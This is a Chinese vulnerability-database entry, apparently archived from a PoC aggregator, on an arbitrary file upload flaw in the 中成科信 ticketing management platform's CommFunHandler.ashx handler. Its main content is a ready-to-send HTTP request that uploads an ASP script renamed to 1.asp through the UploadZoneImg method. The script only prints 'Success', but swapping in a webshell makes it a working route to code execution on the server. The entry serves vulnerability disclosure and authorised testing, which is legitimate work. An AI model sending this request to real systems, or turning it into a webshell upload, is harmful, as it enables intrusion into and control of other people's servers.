---
title: 中成科信票务管理平台CommFunHandler.ashx任意文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 中成科信票务管理平台
published: '2024-06-19'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/9b7f3c56-3a8c-4ee4-823f-607050404c0d
biupoc_url: https://poc.biu.life/ti/-VIN4clE2PBNR3tpFftdDB5qPwjTckbs1eVjcB1GPXhcaE79g4k234Uop2pVCmAjVRmA-z0zakb56r3LVpa4e4dEux5wlR8FiscvEIR_oalpj-vUrqLCDEnKFAulgQCs9uzP7w
references: []
---

# 中成科信票务管理平台CommFunHandler.ashx任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-VIN4clE2PBNR3tpFftdDB5qPwjTckbs1eVjcB1GPXhcaE79g4k234Uop2pVCmAjVRmA-z0zakb56r3LVpa4e4dEux5wlR8FiscvEIR_oalpj-vUrqLCDEnKFAulgQCs9uzP7w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：中成科信票务管理平台
- **收录日期**：2024-06-19
- **PoC 状态**：Public

## 描述

文件上传漏洞发生在应用程序允许用户上传文件的功能中，如果上传功能未能正确地验证和限制上传文件的类型和内容，攻击者可能利用此漏洞上传恶意文件，如包含可执行代码的脚本文件，从而在服务器上执行任意命令，控制或破坏系统。

## PoC

```http
POST /SystemManager/Comm/CommFunHandler.ashx HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: en
Connection: keep-alive
Content-Length: 896
Content-Type: multipart/form-data; boundary=--------------------------354575237365372692397370
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.93 Safari/537.36


----------------------------354575237365372692397370
Content-Disposition: form-data; name="file"; filename="1.txt"
Content-Type: image/jpeg

<%
Response.Write("Success")
%>
----------------------------354575237365372692397370
Content-Disposition: form-data; name="fileName"

1.asp
----------------------------354575237365372692397370
Content-Disposition: form-data; name="Method"

UploadZoneImg
----------------------------354575237365372692397370
Content-Disposition: form-data; name="solutionNo"

----------------------------354575237365372692397370
Content-Disposition: form-data; name="siteNo"

1
----------------------------354575237365372692397370
Content-Disposition: form-data; name="showNo"

1
----------------------------354575237365372692397370
Content-Disposition: form-data; name="showingNo"

1
----------------------------354575237365372692397370--
```

独立文件：[`pocs/2024/2024_中成科信票务管理平台commfunhandler-ashx任意文件上传漏洞.http`](../../pocs/2024/2024_中成科信票务管理平台commfunhandler-ashx任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/9b7f3c56-3a8c-4ee4-823f-607050404c0d
- 无
